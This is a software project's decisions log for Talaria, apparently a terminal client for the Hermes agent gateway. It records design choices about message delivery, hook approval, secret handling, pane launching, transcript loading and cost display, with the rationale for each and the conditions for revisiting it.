# Decisions - talaria

> Repo-scoped tactical decisions with rationale and revisit conditions.

## 2026-12-24

### Whether to notarize the macOS archives

**Context.** The [October decision](#defer-apple-notarisation) deferred Developer ID signing
and Apple notarisation. Section 7 of the [Talaria 1.0 stability promises](#talaria-10-stability-promises)
requires checksums and build attestations for each archive and leaves Apple signing and
notarisation open for this decision.

**Decision.** Keep the deferral. Talaria 1.0 can ship macOS archives without Developer ID
signing or Apple notarisation.

**Rationale.** `brew install infiquetra/talaria/talaria`, `gh release download`, `curl` and
`talaria update` do not add `com.apple.quarantine`. For standalone archives, `SHA256SUMS`
checks the download and `gh attestation verify` checks where it was built. For a browser
download, the [install guide](../install.md#macos-and-downloads-from-a-browser) describes
running `xattr -d com.apple.quarantine talaria` after both checks. Making notarisation a
release requirement would also make `.github/workflows/package-build.yml` depend on an
Apple signing certificate and notarisation credentials for every release.

**Revisit when.** The operator approves signing and notarisation as a release requirement.

## 2026-12-30

### A message to a room keeps its id until the room says where it is

**Decision.** Each message gets one id when Enter is pressed. Hermes takes an id once, and the log carries `user:` with the SHA-256 of it. When the
answer is lost, Talaria waits, reads the state and then the log from the number that was the newest before the send, and
looks for that id. If it is there, the message is done. If the log was read to its end and it isn't, the same id is sent again. Two sends of one id can't make two messages, so
a request that was still on its way does no harm.

**It ends.** Some minutes after Enter nothing is sent again by itself: a person doesn't expect turns on a model for something they
wrote long ago. The text goes back into the box, and if it is sent unchanged, it has the same id. A stop ends it too:
a message that had not arrived would wake the members that a person has just stopped.

**Only two answers mean "not sent":** Hermes says `admitted: false`, or the request never left. Every other error is looked into like a lost answer.

**One message at a time.** While it is not known where the last one is, no second one goes out. Two of them could change places. The second Enter leaves its text in the box.

**It belongs to a Hermes and a room, not to the page.** The search goes on while the page is closed, and never in another Hermes that has a room with the same id.

**A stop has an id too** and is asked for again with it. Hermes keeps the place of the first one in the log, so a repeated one ends nothing that began later. **"Go on" has none**, so it is never
repeated: the log shows whether it counted.

**Rejected.** Sending again at once, without a look: right for Hermes, but the page could not say what is true meanwhile. A file for messages on their way: then
Talaria would send something at its next start, without a key.

**Revisit when** Hermes takes messages with a condition, or shows ids in the log as they were sent.

### Who answers is computed as Hermes computes it, and only from what Hermes says

**Decision.** The line above the box comes from the members, the names and the routing in `groups.state`, with the rules of `resolve_mentions` in Hermes v1.1.1. A
handle and the name of a profile on this Hermes both count. A name that nobody has wakes everybody, and so does `@ada.` with its dot: the line says that before Enter. The
tests have a list of 22 texts, and the function of Hermes gave the same members for each.

**Where a model decides, no number is claimed.** With a lead or automatic routing the line says who decides, and the most that it can be. Without the routing it says that it isn't
known. It never says fewer members than can answer in the first round. Later rounds depend on the answers, and the line says so where there is room.

**Rejected.** A question before each message: people learn to press Enter twice. A price: Hermes doesn't tell the model of each member.

**Revisit when** Hermes can say who would answer a text.

### `/fleet` calls the session of a member by the name of its room

**Decision.** Hermes titles such a session `Group: ` and the id of the room. Talaria puts the names of the room and the member in when it knows them. It learns them from every list that `/rooms` reads. When
a session has an id that is not known, it asks for the list once for each connection, also with no page open, because an alert names the session too. The name is only shown: nothing is renamed in Hermes, and an id that isn't found stays as it is.

**Revisit when** Hermes puts the name of the room into the title.

### A word that the contract does not have is read and kept, and never stands for one that it has

Hermes adds words to its lists between two releases, and one new word made the whole answer unreadable
([measured](LEARNINGS.md#2026-12-30--one-new-word-kept-a-session-from-opening)).

**Decision.** The generator, not a person, opens every list of words that Hermes sends. The enum gets a last variant
`NotInContract(Word)` with the word as it came. For a union whose members a word tells apart it holds the whole value.

- **The compiler asks.** A `match` that names the words doesn't build without an answer for the new variant, also after the next `hermes-sync`.
  So a `match` over such an enum has no `_`. `==` and `matches!` are not checked: there the unknown has to fall on the side that says less.
- **What Talaria sends stays closed.** The generator reads from the parameters and results which way a type goes. A type that goes both ways has
  two forms: `Scope` for what is read and `SentScope` for what is sent.
- **The word can't come from Talaria.** `Word` has no constructor; only reading an answer makes one. It is kept once per word in memory, up to 4096
  words, so the enums stay `Copy`. Shown, it is one line of at most 40 characters without control characters. Serialised, it is what Hermes sent.
- **On screen** it stands as Hermes wrote it, or nothing is said. It is not a warning: a person can do nothing about it.
- **Approvals.** The kind only reaches the card. No answer depends on it, and nothing in Talaria says yes by itself. A new kind is titled
  "Approval needed: spend", its command has no `$` before it, and in a small window its description goes first, because only that says what a yes
  means. While a part of the description is out of sight, Enter does not allow it.
- **A waiting question that is no approval** is shown with all that Hermes says, and closes when Hermes says that it is over. It can't be answered
  here: Hermes takes an answer only through the call of its kind, and there is none for a new one.
- **A turn that ended in a new way** is neither completed nor failed. The session in front says "Hermes ended the turn: WORD." and gives no
  alert. A session in the background stands in the group DONE of `/fleet`, as every one whose turn is over, with "finished" and not "completed". It
  was "failed" before, and the text of the reply was thrown away.

**Not chosen.** *A variant without the word*: the screen and a recording could not say what Hermes sent. *`String` for every list*: the compiler would no
longer check the known words. *Dropping an entry that can't be read*: a waiting prompt or a question would be missing without a trace. *A list of the enums
to open*: somebody would have to remember it.

**Limits.** A new event says nothing: a recording has it. Before, the first of each kind gave a line that named it, which is a warning about a
newer Hermes. A list that stands in the documentation of a field and not in the contract isn't covered.

### A prompt that Hermes took comes back only when its receipt proves that nothing ran

In the last moment before a stop Hermes can take a prompt, answer it with a notice and call it completed. The words were gone, and
nothing said so.

**Decision.** Talaria remembers what Hermes took until its end is known. When the session is attached on a new connection it asks once
for the receipts of what is still open. A prompt whose receipt proves that it did not run goes back to the person, in the way of every
[prompt that waits](#a-prompt-that-waits-for-hermes-is-sent-at-most-once-and-its-id-decides-it), with Hermes's own reason.

1. **All signs together, and every doubt means that it ran.** `terminal`, `completed`, a result with a final text, no messages, no usage,
   and neither `persisted_turn` nor `api_calls`; one of these two with nothing in it is a doubt. A second run costs money and can
   change files twice. A prompt that is not given back is as bad as before.
2. **The words of the notice decide nothing.** Hermes translates them. They are only shown. But there have to be some: Hermes also answers
   with nothing when it keeps a message for a turn that runs, and that one is not lost.
3. **A command is never asked about.** Its receipt has the same form. What a command is, is read as Hermes reads it.
4. **Nothing is sent again by itself.** A plugin of Hermes can take a prompt and answer it without a turn, and its receipt then looks the
   same. The person reads the reason and decides.
5. **An end that came is not always the end of a turn.** Hermes [usually still sends](LEARNINGS.md#2026-12-30--the-result-in-a-receipt-tells-a-lost-prompt-from-one-that-ran)
   `message.start` and `message.complete` for a lost prompt, with the notice as its text. A turn that ran names stored rows or what was
   used, or isn't `complete`. The end only decides whether a receipt is asked for. The receipt decides the rest.
6. **One receipt for a prompt, and none without a reconnect.** A stop ends every connection, so there is no loss to look for before one. A
   prompt that has not ended yet is asked about again only when its end then comes with nothing but a text.
7. **A notice without a stop is an answer.** Hermes also sends one at a limit of sessions, or when a plugin takes the prompt. When a later turn of the
   session runs on the same connection, the prompt is settled. Otherwise it would come back at a restart hours later.

The rule and the list are in [`taken.rs`](../../crates/talaria-core/src/queue/taken.rs) of the core. The application's `waiting.rs` acts on them.

**Left out.** A prompt whose end was still open when Talaria was closed: the text is in the prompt history. `/bg` and a reply in `/fleet` to a
session of another connection ask for no receipt, and did not before. `talaria -p` and the agents of a workflow need nothing: Hermes calls a
lost prompt of theirs `failed`, and they say so. An editor that uses Talaria as its agent shows Hermes's notice as the answer.

**Revisit when.** Hermes keeps such a prompt for the next process, or gives it an outcome of its own.

### A letter in a hint is the letter to type

**Context.** `/changes` showed `X discard` for Shift+X, and `/messaging` showed `X remove` for `x`. The first came from a text, the second
from the label of the key map, which wrote every letter as a capital.

**Decision.** What stands in a hint is exactly what works. A bare letter is written small, a letter with Shift as `X` where the
line is short and as `Shift+X` where the key map names it. With Ctrl or Alt the letter is a capital, as in `Ctrl+X`. No key changed,
only labels.

- **The key map.** `KeyChord::parse` reads every label of a bare key or of one with Shift back as the same chord. A test does this for each
  default key. `Ctrl+X` stays as it is written everywhere, although a capital in `[keys]` means Shift.
- **Letters in texts.** `key_hints.rs` reads the source of the pages, takes each letter that stands in a hint and asks the key map, or
  the file that reads fixed keys, whether that very letter does something there. A file with hints that the test does not know fails
  too, so a new page has to say where its keys are read.
- **A capital only where Shift is needed.** The planner, the swarm charter and the workflow results showed capitals and took most of
  them both ways, but not `C` and `P` in the planner. They now show small letters, as every other page. The keys they take are the same.

- **Numbers that answer.** On a card a number answers without Enter, as [the seat guide](../herdr-seat.md#approval-cards) always said. The hint now says "1-4 answer at once",
  not "choose". An Enter within 750 ms after it does nothing, held or not: the card is gone by then, and the list behind it would open a
  session. After another key, Enter counts at once.

**Limits.** The test knows that a letter does something on the page, not that it does what the words say. A letter that a text names does not
follow a key that a person has bound anew; `/changes` and `/models` still have such texts.

### A room is followed by its numbers, and every request has a cause

**Decision.** `/rooms` asks Hermes when it opens, when a key asks for something, when a row comes onto the screen, when Hermes says
`groups.changed`, and when a connection is back. There is no timer that repeats. While the page is closed, or `/fleet` stands over it, a change
costs nothing; on the way back from `/fleet` the page reads once if something changed. A request that gets no answer is tried again at most five
times with growing pauses, and then the page says so.

**No message is missing or doubled because the numbers decide.** The events of a room are numbered 1, 2, 3 without a hole. A page of the
log is taken only if it goes on at the last number that is here; what is here already is passed over. Older messages are read forward in parts and put in
when they reach the oldest one that is here. A room is another one when its `authority_epoch` or the time it was made is another, or
when its newest number is lower than the last one here. Then it is read from its start, because nothing that is here belongs to it.

**One read at a time.** A change of an open room reads the state of it, and a page of the log only if the state names a newer number. A change
that comes during that is kept and read once afterwards. In the list, a change reads the state of the rooms that it names: one small answer,
also when a room says it every second while an approval waits. The marks of the other rows are read when they are on the screen, three at a time.

**An answer counts only for the request that waits for it.** Each request has a number of its own. A lost connection, another room or a closed page
takes the number back, so a late answer can't put anything old onto the screen.

**A room is gone only when Hermes says so twice.** `invalid_params` and `permission_denied` are the answers for a disbanded and an unknown room, and
also for other errors. After one of them Talaria asks for the state once more, disbanded rooms included, and only that answer ends the room.

**The reader's place is a message and a row in it.** Nothing that is put in above or below moves it, and another width keeps the message.

**An approval is not answered in the room.** The session of the member is in the fleet, and Alt+A finds it. A second way to say yes would
be a second place for the same mistake. The room says who asks and what, and names the way.

**Left out:** which turns began, which tools a turn used, and that a discussion came to rest. They are in the log, and the lines above the messages say the
same while it matters. An event that Talaria doesn't know is left out too, never shown as it came.

**Rejected.** Reading all rooms for their marks: with a hundred rooms, that is a hundred reads for a screen of twenty. Asking the log
alone: it says nothing about a turn that runs, waits or was lost.

**Revisit when** `groups.list_all` says what waits in a room, or `groups.changed` says what changed.

## 2026-12-29

### The page of webhooks says when an address does not answer, and never that it does

**Decision.** The page in `/messaging` shows what `GET /api/webhooks` lists and puts one line above it: whether the webhook part of Hermes
can answer. That line comes from two answers that can disagree. The list knows `config.yaml` only; the row `webhook` of
`/api/messaging/platforms` also knows `.env` and the gateway that runs. Where they differ the page says what each means and doesn't
choose. It never says that a webhook works: nothing Hermes tells proves it.

- **Address.** The profile stands in front, as `/p/PROFILE/webhooks/NAME`, when the entry names one. v1.1.1 doesn't, so the page then
  shows Hermes's own address and says what can be missing. A port from `.env` is named as a doubt, not computed: Hermes hides its value.
- **One gateway for all profiles.** It reads the list of its own profile. In another profile the page says that none of these answers, and
  the command it offers makes the webhook where it does ([measured](LEARNINGS.md#2026-12-29--the-address-that-hermes-lists-for-a-webhook-is-often-not-the-one-that-answers)).
- **A change is for the row that was shown.** The list is read before it, and all that Talaria keeps of the row has to be the same, with the
  time it was made: a webhook that was removed and made again under its name is another one. Hermes has no condition for a change, so
  the moment between that read and the request stays open.
- **Names.** Hermes looks a name up in small letters. `Alerts` in the file would hit `alerts`, so a name that Hermes doesn't give itself
  can't be changed here.
- **Switching doesn't ask, removing does.** A switch is undone by the same key. A held key switches once.
- **Hermes's words are left out.** Other pages show the sentence of a refusal. Here it could quote a secret, so the known ones are told
  in Talaria's words and the others by their number. Description and prompt are dropped where the answer is parsed.

**Left out.** Making a webhook, because Hermes answers with its secret. The switch of the whole webhook part by `/api/webhooks/enable`,
because it restarts the gateway; the row in `/messaging` does it. The webhooks of `config.yaml`, because no route lists them.

### A key stays with the provider it was stored for, and the review names what the page does not show

A save of named routes replaces the whole list in Hermes, and a route holds more than the page shows. Hermes shortens the key of a route in
`GET /api/delegation/routing`, but `GET /api/config` has it in plain text.

**Decision.**

1. **What was read goes back.** Every route is sent as it was read, with only the fields that the person changed replaced. That holds for
   fields that Talaria has never heard of. The old name goes along (`original_name`), so Hermes finds the key of a renamed route.
2. **The review names the rest.** For a changed route it lists what stays, such as "its key, 1 fallback". Otherwise a person who changes a
   name has to guess whether the key is still there. It also names what Hermes itself will drop.
3. **Another provider gets no key and no address.** Hermes would send the stored key to the new provider. The page leaves out the
   key, the address, and every field that can hold one of them: request settings, a protocol, and any field with an address in it or with a name
   like a key. The review says so with the name of the old provider. Fallbacks and instructions stay: a fallback has a provider of its own.
4. **A key that is a variable moves as the variable.** Hermes finds `${NAME}` again by the name of the route. For a renamed one it would write
   the value into `config.yaml`, so Talaria sends the variable itself. LEARNINGS.md has the measurement.
5. **Three looks.** One when the page opens, one when the review opens, and one directly before the write. The lists are compared
   whole. After a lost answer Talaria looks again and says one of three things: saved, not saved, or something else.
6. **The plain key goes no further than the decoder.** `config_without_routes` takes the routes out of the configuration before anything else
   gets it, and keeps names of fields and of variables. The types that hold values print only the names of their fields.

**Limits.** Hermes has no version of the list. A change between the last look and the write is lost, and a new key with the same shortened form
isn't noticed. Hermes drops unknown keys beside the list and in entries of profiles.

**Not chosen.** *Asking what to do with the key at a change of provider*: there is no case in which the old key is right. *A switch to
named routes without a route*: Hermes takes it, and then the agent has nothing to choose from.

### A hook is allowed only by a person who has seen its whole command

**Decision.** An allowed shell hook runs unasked from then on with the rights of the person. The question in `/hooks` is built for that:

- **What is sent is what was shown.** Hermes takes the space around a command off before it saves it, by Python's rule, which also counts
  U+001C to U+001F and U+0085. [`text.rs`](../../crates/talaria-core/src/hooks/text.rs) does the same before the question. `approve` is always sent,
  because Hermes allows the hook when it is missing.
- **`${NAME}` is refused.** Hermes stores and allows the text as it is, and then puts the value of the setting there when it reads its
  configuration. The command that would run is another one than the one that was allowed, and Hermes lists it as not allowed
  ([measured](LEARNINGS.md#2026-12-29--hermes-allows-the-text-of-a-hook-and-lists-what-it-became)).
- **Nothing in a command can pass for something else.** Control characters stand there as their pictures; letters that are written from the
  right, marks that change the letter before them and characters without a shape stand there as codes. A line below counts them. Letters
  outside ASCII stay, and are named, because one of them can look like a Latin one. The command is cut at the edge and not between words.
- **An answer counts only after every row was on the screen**, one page after the other, 250 ms after the last of them and 750 ms after any
  other key. A key that repeats counts for nothing. That goes for "Cancel" too, or a held Enter would run back through the form.
- **"Add without allowing" is offered only where it is true.** Hermes allows a command at an event, not one entry. If the pair is allowed
  already, or `hooks_auto_accept` is on, the choice isn't there and the question says why. A permission without a hook is not in
  the list, so the choice can't be left out then. The question says that the hook runs in that case, and the page says after the
  answer whether it does.

**A removal names what goes:** every entry with this command at this event, and the permission at every other event. Hermes takes a
permission back also for an event that has no hook now; the list can't show that one, so a line says it in general.

**Rejected.** Masking a key in the question: the person would allow a text that they haven't seen. Asking for the word "yes": the pause and
the rows do the same without typing.

**Revisit when** Hermes can change a hook or allow one that is there, or gives each entry a number.

### What the page of hooks says comes from the list that is read after the change

**Decision.** [`change`](../../crates/talaria-app/src/hooks.rs) reads the list, compares the part that the question told about, sends the
change once, and reads the list again whatever the answer was. The sentences about the state come from that last list only.

**Why.** No answer of Hermes says enough. A 404 to a removal has taken the permission back. A 200 to an addition doesn't say whether the
hook is allowed. A lost answer or an error 500 says nothing. The first read is there because another program can change the list while the
person reads: a yes to one hook is not a yes to two. Then nothing is sent and there is a new question. Between that read and the change
there are still some milliseconds, for which Hermes has no guard; the last read tells what came of it.

**A closed page doesn't lose the outcome.** The change goes on, and its outcome comes as a notice without the command. No second change goes out
before that.

**Rejected.** Reading the list by a timer, to show when Hermes takes a change up: the list doesn't say that.

### A pane counts as open when Zellij lists it, and no shell reads the command

O in `/fleet` and `/agents` opens a session in a new pane. In Herdr and tmux Talaria makes a shell and types the command into it. Zellij can
be asked the same way, but its answers prove little: a program that does not exist gives exit code 0 and a number, and so does typing into
a pane that is gone.

**Decision.**

1. **One call makes the pane and starts Talaria.** The program is `/bin/sh` with a fixed script that runs its arguments and then becomes the
   person's shell. Program, id and profile are arguments, so no shell reads them, and the check that refuses quotes and blanks stays in
   front all the same. An error of Talaria stays readable, and `exit` closes the pane.
2. **Then Talaria asks Zellij for its panes.** If the number is not there, or the list does not come, Talaria says so and shows the command.
   After that it never tries again, because the first pane may still come.
3. **A Zellij that does not answer costs five seconds, and the look at the panes at most two more.** All of it runs beside the reader of keys, so
   nothing waits for it.
4. **Zellij is told the session by name, and once more without it if there is none of that name.** A renamed session is found that way when it
   is the only one. The first call opened nothing, so this makes no second pane.
5. **The focus moves with a call of its own.** The option that puts a pane near another one does not give it the focus in 0.46.0.
6. **The version is not asked for.** An older Zellij refuses `--no-focus` by name, opens nothing, and the notice says that it is too old.
7. **Herdr, then tmux, then Zellij.** The variables don't say which one is inside the other, and whoever had panes before keeps them where
   they were. A Zellij that was started inside tmux therefore gets the new pane in tmux, outside of itself. `multiplexer = "zellij"` is the way out.
8. **The folder is that of the session, for all of them.** It was the launch folder of Talaria. A remote session gets none, because its
   folder is on another computer, and its command names the remote.
9. **A notice with a command is never cut.** It takes the rows that it needs, and a row that goes on ends with a backslash, so what is copied
   from the screen runs. If there are too few rows, the sentence gives way.

**Not taken.** Typing into the new pane, as in tmux: it needs a second call whose exit code says nothing, and the shell might not be ready.
A plugin for Zellij: it asks the person for rights and has to be kept up.

**Revisit when.** Zellij says in its variables what it runs in, or `new-pane` fails for a program that is not there.

### "Finished while Talaria was closed" is a claim about Hermes and about every window

Hermes keeps no time at which a turn ended, and nothing in its answers says what time it is there. Talaria can also be open in several
windows, and it can be killed.

**Decision.** Talaria says it only when every part of the sentence is true, and says nothing otherwise.

1. **Finished** is a session with a message, active after the kept time, that rests now. It rests when Hermes ended it, or when its row
   has an empty word for what the agent does and the fleet does not see it at work. Jobs, subagents, chats, single questions, archived
   ones and those that a person ended are left out: nobody waits for them, or somebody was there.
2. **One question for each profile, at the start.** `GET /api/sessions` has live and stored sessions in one answer. `session.list` would
   need two. How a turn ended is asked when the fleet view opens, and only for the marked sessions that are still live.
3. **The time is the clock of Hermes.** It is the `Date` of that one answer or the newest activity in it, whichever is later, and it goes
   on by the uptime of this computer. It is never ahead of the truth, so an error counts one too many and never one too few.
4. **The start writes before it speaks.** If the file can't be written, there is no line and no mark. Otherwise the same line would come
   at every start. The end writes again, before anything slow. A killed Talaria leaves the time of its start.
5. **What was in front counts as seen.** `Date` has whole seconds, so the end of the last turn can look later than the end of Talaria. The
   file keeps the session in front with the latest time that this can have been.
6. **Closed means that no window is open.** Each window holds a shared lock on a file for its gateway, which the system takes away however
   the window ends. A window that starts beside another one moves the time and says nothing.
7. **The mark lives in memory.** It goes when a person opens, peeks, ends or archives the session, and with the program.

**Revisit when** Hermes sends the time at which a turn ended, or says without a delay that a session works.

### Older history is put in only where both parts are known to meet

Hermes leaves the oldest messages out of the reply that opens a long session. `session.transcript` has all of them, in pages from the
newest to the oldest. The two replies share no name for a message.

**Decision.** Going up at the top of the transcript view loads what is missing and puts it in its place
([`older`](../../crates/talaria-core/src/session/older/mod.rs)).

1. **A message is known by its role, its stored time and its tool call** ([`seam.rs`](../../crates/talaria-core/src/session/older/seam.rs)).
   The id of its row does not serve: the rows of tools have none, and a compaction gives new ones. A row with neither a time nor a call is
   compared by its words.
2. **What the pages have between two common messages is what was missing there.** So the hole can also be in the middle, which is where it
   is after a single compaction, since Hermes keeps the first messages.
3. **If the order is not certain, the loaded part goes.** That is when both sides have something of their own between the same two common
   messages, when the common messages stand in another order, when a page repeats or overtakes a loaded one, when Hermes says that the
   place is no longer valid, and when the session was read again and no longer meets the pages. One line says so, and the next step starts
   anew. Nothing is repaired by guess.
4. **Every loaded row is kept, also those that the session shows.** After a compaction or a break in the connection the session begins
   elsewhere, and then the loaded part is compared again instead of loaded again.
5. **Nothing loads by itself.** The only thing that is asked without a step is whether this Hermes has the read, when the view opens on a
   session that Hermes says it has cut. A page that holds only what is on the screen is followed by the next one, because the step has
   brought nothing yet. Leaving the view stops the request.
6. **At most 20,000 older rows or 32 MiB.** They are freed with the session.
7. **The older cells stay beside the session and not in it.** Scrollback, `/copy`, `/export` and prompts read the session, so they can't
   pick one up. The view gets both through one list that joins them ([`view.rs`](../../crates/talaria-core/src/session/older/view.rs)).

**Where Talaria attaches without the history.** With `omit_messages`: the agents of a workflow, by its page and by the runner itself, the second read of `talaria -p`, and what comes after an answer that was too large, which is a second try for a peek and for the first read
of `talaria -p`. When the link of such a session breaks, it is attached again in the same way, or the large answer would break the next one
too. A peek then reads the last page of the stored transcript, up to three times if messages arrive meanwhile. Opening, resuming, rewinding
and the first try of a peek ask for everything, since they show it. If Hermes sends the messages although nobody asked, they are used.

**Measured.** Stock Hermes v1.1.1 with a scripted model. A session of 961 turns opened with the turns from 592 on. Four steps up led to
the first prompt, while 60 turns with compactions ran, the gateway was killed and started again, and one more turn ran. A walk from the top
to the end found each of the 961 prompts once, in order and with a time. So it did after a rewind, after a single compaction with the hole
in the middle, and with `sessions.max_resume_messages` lowered to 500. The `pager` benchmark, an unoptimised build on a busy machine, two rounds:
a key with its frame took 5.7 and 6.6 ms (median) below 20,000 older messages, 5.4 and 5.5 ms without them. Putting in a page of 500 rows
above 20,000 took at most 37 and 45 ms.

**Rejected.** The id of the row as the seam, for the reason above. Loading the rest in the background, or for a search: a session can have
hundreds of megabytes, and nobody asked. Putting the older cells into the session: everything that counts, copies or commits cells would
have to know them. A small page for the first try of a peek: every other session would need a second request.

**Known limits.** Above `sessions.max_resume_messages` (20,000 rows) Hermes sends only the live messages and does not say that it cut
anything. The banner then comes only after the first step up. If Hermes also continued such a session under a new id after a compaction, the
transcript has only the messages since then, and Hermes doesn't say that either. The older part is not kept when another session comes to
the front.

**Revisit when.** Hermes gives each message one name in every reply, or says in the reply of `session.resume` where its messages begin.

### Calls of a tool server share a receipt only when they are the same tool and all succeeded

**Decision.** In `compact` and `full`, consecutive successful calls of one tool of a tool server or connector are one receipt with the
name and the number. [`tool_runs.rs`](../../crates/talaria-core/src/session/tool_runs.rs) holds the rules, beside those for Hermes's own
read-only tools, which stay as they were.

- **The same tool** has the same `name`, `app` and `action` in its label. The words on the screen are the same for `lab_two` and
  `lab-two`, and the name is the same for two accounts of a connector. The name of the call doesn't count, because a call through the
  bridge is stored as `tool_call`. A call without a label, or with several, never joins.
- **What ends a run:** a failure, a stop, a note about an approval, another tool, text, reasoning, a question, an approval, a lost
  connection and the end of the turn.
- **A stopped call is told apart by its result**, because Hermes reports it without an error
  ([measured](LEARNINGS.md#2026-12-29--a-stopped-call-can-arrive-as-a-success)). Only the beginning of the result counts, so a tool that
  quotes such a sentence isn't taken for stopped. After a stop from this window Talaria used to drop every event of the turn. It now takes
  the end of a call of a tool server that is still shown as running, because such a call can have changed something. Without that event
  the line says `not finished`, as before.
- **The receipt never says "read" or "explored"**, and no failed or stopped call is inside its number. These tools can change things
  outside, and Hermes doesn't say which of them only read.
- **A note about an approval is the word of the tool.** It is shown as that and is not in the permissions log, or a server could write
  there that the person had agreed.

**The finished calls wait in the live region** until the run ends, so that scrollback gets the receipt once. With the setting off, and in
`quiet` and `off`, nothing waits.

**Rejected.** A list of what the calls were about, as in `Explored`: the arguments of a foreign tool have no field that is known to say it.
One setting for both kinds: a person can want to see each call that may change something and still have reads as one line.

**Revisit when** Hermes says of a call that it was stopped, or stores the outcome of a call.

### The page of a toolset says only what Hermes says

**Decision.** [`toolset.rs`](../../crates/talaria-core/src/capabilities/toolset.rs) holds the answer of
`GET /api/tools/toolsets/{name}/config`, and the page of `/capabilities` draws no conclusion that this answer doesn't have.

- **"Ready" is shown as Hermes's word.** Tavily, Firecrawl and the free rows are ready without a key, and no key is ever tried. So the
  provider has its state and each key has "set" or "not set" beside it.
- **"In use" needs `is_active` or `active_provider`.** For web both can be missing although a search works, because Hermes then chooses by itself,
  and two rows of Exa share one backend. The lines above the list then name the backend from
  `active_search_backend` and `active_extract_backend`, and no row is marked.
- **After every change the state is read back, and the message comes from that.** Hermes answers 200 to the choice of a provider that the
  administrator's `config.yaml` overrides, and choosing a whole provider leaves `web.search_backend` and `web.extract_backend` as they are.
  The receipt alone would report a success that isn't one.
- **A lost answer is "not known"**, then the state is read. For up to 30 seconds Talaria looks for the gateway anew, because one that started again can have
  another address. Nothing is sent a second time. For a key that was set
  before, the state can't tell the old one from the new one, and the page says that.
- **Costs come before the choice**: Enter in the list opens the page of a provider and chooses nothing.
- **An install or a sign-in is a command to copy.** `post-setup` runs programs on the computer of Hermes, and its answer comes before its end.

**Revisit when** Hermes says which row serves a use while nothing is chosen, or when it checks a key.

### A typed key of a toolset is only in the field and in its request

**Decision.** The terminal keeps what is typed in a `SecretField`
([`capabilities_wiring.rs`](../../crates/talaria-cli/src/capabilities_wiring.rs)). The state of the page hears only that something was typed or
sent, so no `Debug` output, message or recorded event of it can have the key. When the effect that saves runs, the
screen hands the value over and keeps none. The state asks for the field to be erased whenever it goes away in another way, and so
does the end of Talaria.

**A refusal can quote the key.** Every part of the sentence that has six characters in a row of it is replaced before the sentence
leaves the service, because the client cuts long sentences and can cut one inside the key.

**An address stays readable.** A name that ends in `_URL` holds an address, and a typing mistake in it is found by reading. It takes the same
way as a key otherwise.

**Revisit when** Hermes marks in its answer which values are secret.

### A hit in the messages is a message that Hermes names

`GET /api/sessions/search` answers with ids first, then messages, then titles, in one list. For an id or a title it sends the first prompt
as the text and no role. If no message has all words, it answers with messages that have any of them and does not say so.

**Decision.** `/resume` lists what Hermes finds in messages below the titles, and says no more about it than Hermes does.

1. **Only a row with a role is a hit in the messages.** The others are dropped: the first prompt is not the line it was found in, and the
   list of titles has these conversations already, in the scope that the person chose.
2. **Whether all words are there is read from the line itself.** A row without one of them stays and says "Not all words". That is true
   for a relaxed answer, for words that are too far apart for one line, and for a word in a part that was hidden.
3. **The heading says "in all folders".** No row names its folder, and the route takes none. A filter against the rows that are loaded
   would hide what the person looks for, because the list holds one page.
4. **The rows of a search stay together with it.** Each search has a number with the picker in it. An answer with another number changes
   nothing. The core has no clock: it asks for a pause, and the answer to that names the search too.
5. **The selection holds the conversation, not the place.** If a found conversation turns up among the titles under the id of its first
   part, the selection goes there with it. Down loads the rest of the titles before it goes into the found ones, so nothing is pushed
   in between.
6. **Marks out, secrets hidden, marks in again.** The marks of Hermes can stand in the middle of a token and hide it from the scan. A half word
   at a cut end goes when it could be the rest of a credential, since what it is known by may be cut off.
7. **Words and lines are in no log.** The recorded request has the template of the route and no body, the errors carry no address, and the
   types that hold words or lines print none of them. A full flight recording keeps keys, screens and the
   request for the titles as it did, and privacy.md says so.

The rules are in [`words.rs`](../../crates/talaria-core/src/directory/words.rs) of the core. The question to Hermes is in
[`find_words.rs`](../../crates/talaria-app/src/app/find_words.rs) of the application.

**Rejected.** One list with both kinds in the order of Hermes: the titles would wait for the messages, and move when they come. Ask with
each key: a search of an unknown word reads through every message. Leave out rows without all words: two words that a person remembers
can be in two messages of one conversation, and then nothing would be found.

**Known limits.** Hermes gives 100 rows for a profile and no next page. It finds hidden sessions too, which no list shows.

**Revisit when.** The route names the folder, or says which rows are relaxed.

### A steer is handed over until the turn takes a step, and unread words come back

**Decision.** Hermes answers `queued` to every steer that it accepts, also to one that no request will carry any more
([measured](LEARNINGS.md#2026-12-29--hermes-answers-queued-to-a-steer-and-what-then-happens-to-it-depends-on-the-turn)). So Talaria says "handed over", keeps
the words and watches the turn ([`handed.rs`](../../crates/talaria-core/src/queue/handed.rs)). One rule holds for the composer
(Alt+K, `/steer`) and for the fleet view.

- **Read** is what follows a new request: a text, a thought or the next tool call. A tool result or `agent.step` after the words
  shows that request, and Hermes puts the words into it. The stored row of the steer with its `submission_id` says it too.
- **A text without a new request is no step.** It answers a request that was on its way before the words. The very first request of
  a turn doesn't count either: Hermes had built it before.
- **Words for the last answer** go into one more request that Hermes adds. Talaria can't prevent that, and must not give them back,
  or they would be sent twice.
- **Unread** is everything else when the turn ends. The words come back: into the reply line, in front of what stands there, or
  into an empty draft, with the full text in a notice. Enter sends them as a new prompt.

**Talaria sends nothing by itself.** A prompt starts a turn and costs money, and after the end of a turn the words may no longer fit.

**The remaining doubt goes to the person.** Between a tool result and the text that follows, a turn can end by a stop
after the agent has read the words. They then come back although they were read. The other way round words would be lost. After a stop
during a tool, Hermes keeps the words in the conversation, so with Enter the next request has them twice: once as a remark, once as the
prompt. The person decides that; without Enter nothing would act on them.

**Without an answer** the words stay in the line, and the same words can't be steered a second time.

**The older rule of the composer stays**: a steer that Hermes refuses because the turn is over is queued as the next prompt, because
the person pressed the key in the conversation where they see it run. The fleet view only leaves the words in the line.

**Revisit when** Hermes says in an event that a steer was read or dropped.

### A cost in the fleet is shown only when Hermes stands by it

**Decision.** A session that Talaria has open reports its own cost. Every other row takes it from `GET /api/sessions` of the dashboard,
because no form of `session.list` has it. [`cost.rs`](../../crates/talaria-core/src/fleet/cost.rs) holds the rules.

- **A sum counts only with a status or a source**, as in Hermes itself. A route without prices has the sum `0.0` and no status,
  and after a change from a priced to an unpriced model the sum lacks a part and the status is `unknown`. Both stay empty.
- **`included` shows `incl.`**, or the sum when an earlier part of the session had a price.
- **The number of the session itself wins** over a list that was asked for before it, and over a smaller one: a cost only grows.
- **No timer.** The list is read when the view opens and one second after a turn in it has ended, so ends close together are one read.
  No session is attached for a number.

**A gateway without the route or the fields** shows the view as before, without a notice, and isn't asked again until the view opens anew.

**Known gap.** The list has the 100 sessions that were active last. An older live session stays empty.

